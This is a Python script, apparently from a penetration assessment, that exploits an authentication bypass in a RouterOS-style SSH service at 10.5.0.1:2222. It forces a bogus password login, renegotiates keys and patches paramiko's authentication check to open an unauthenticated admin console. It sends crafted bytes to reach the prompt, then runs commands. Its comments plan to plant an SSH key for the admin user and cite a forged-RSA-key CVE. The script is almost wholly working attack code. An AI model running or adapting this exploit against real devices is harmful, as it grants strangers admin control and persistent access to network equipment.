# Item 2: insert ONE throwaway ed25519 test key for user=admin via the proven
# unauthenticated full-admin channel, then prove + remove.
import socket,time,re,paramiko,sys,os
HOST,PORT="10.5.0.1",2222
PUB="keys/cairn-assessment-2026-12-10.pub"
identity=b"0"; mask=b"4294967295"; veof=b"\x04"

def admin_console():
    s=socket.create_connection((HOST,PORT),timeout=10)
    t=paramiko.Transport(s); t.banner_timeout=10; t.auth_timeout=10; t.channel_timeout=10
    t.completion_event=None; t.start_client(timeout=10)
    try: t.auth_password("-2","x")
    except Exception: pass
    t.renegotiate_keys()
    try: t.is_authenticated=lambda:True
    except: pass
    chan=t.open_session(timeout=10); chan.get_pty(term="vt100",width=120,height=40)
    chan.invoke_shell(); time.sleep(0.6)
    chan.send(identity+b"\x00"+mask+b"\x00"+veof+veof)
    buf=b""; end=time.time()+12
    while time.time()<end:
        if chan.recv_ready():
            buf+=chan.recv(65536)
            if b"\x1b[6n" in buf: chan.send(b"\x1b[24;80R"); buf=buf.replace(b"\x1b[6n",b"",1)
            if b"] >" in buf: break
        time.sleep(0.02)
    return t,chan

def run(chan,cmd,settle=0.8,tmo=8):
    chan.send(cmd.encode()+b"\r"); b=b""; end=time.time()+tmo
    while time.time()<end:
        if chan.recv_ready():
            b+=chan.recv(65536)
            if b"] >" in b: break
        time.sleep(0.02)
    time.sleep(settle)
    while chan.recv_ready(): b+=chan.recv(65536)
    return re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1bZ","",b.decode(errors="replace"))

def try_sftp_write():
    # Try authenticated SFTP via forged RSA key (CVE-2026-67276) — needs admin RSA pubkey, unknown.
    # Instead try SFTP over the bypassed transport directly.
    s=socket.create_connection((HOST,PORT),timeout=10)
    t=paramiko.Transport(s); t.banner_timeout=10; t.auth_timeout=10; t.channel_timeout=10
    t.completion_event=None; t.start_client(timeout=10)
    try: t.auth_password("-2","x")
    except Exception: pass
    t.renegotiate_keys()
    ch=t.open_session(timeout=10)
    return t,ch

pub=open(PUB).read().strip()
print("[*] throwaway pubkey:",pub[:60],"...")

t,chan=admin_console()
print("[+] unauthenticated full-admin console up")
# RouterOS: write the pubkey into a file using /file add? Console cannot take file content.
# Use the console 'import' by first creating the file via the "file add" with contents is not supported.
# Demonstrator: create the pubkey file using /tool fetch from our own listener OR use the
# built-in ability to add a scheduled script that writes the file.
# Simplest verifiable route: use the console to add an ssh key via the import of a file we
# place on disk. We can create the file with a one-off script command using :put with file= feature.
print("[*] checking file namespace + import capability (read-only)")
print(run(chan,"/file print")[:600])
print(run(chan,"/system resource print")[:200])
t.close()
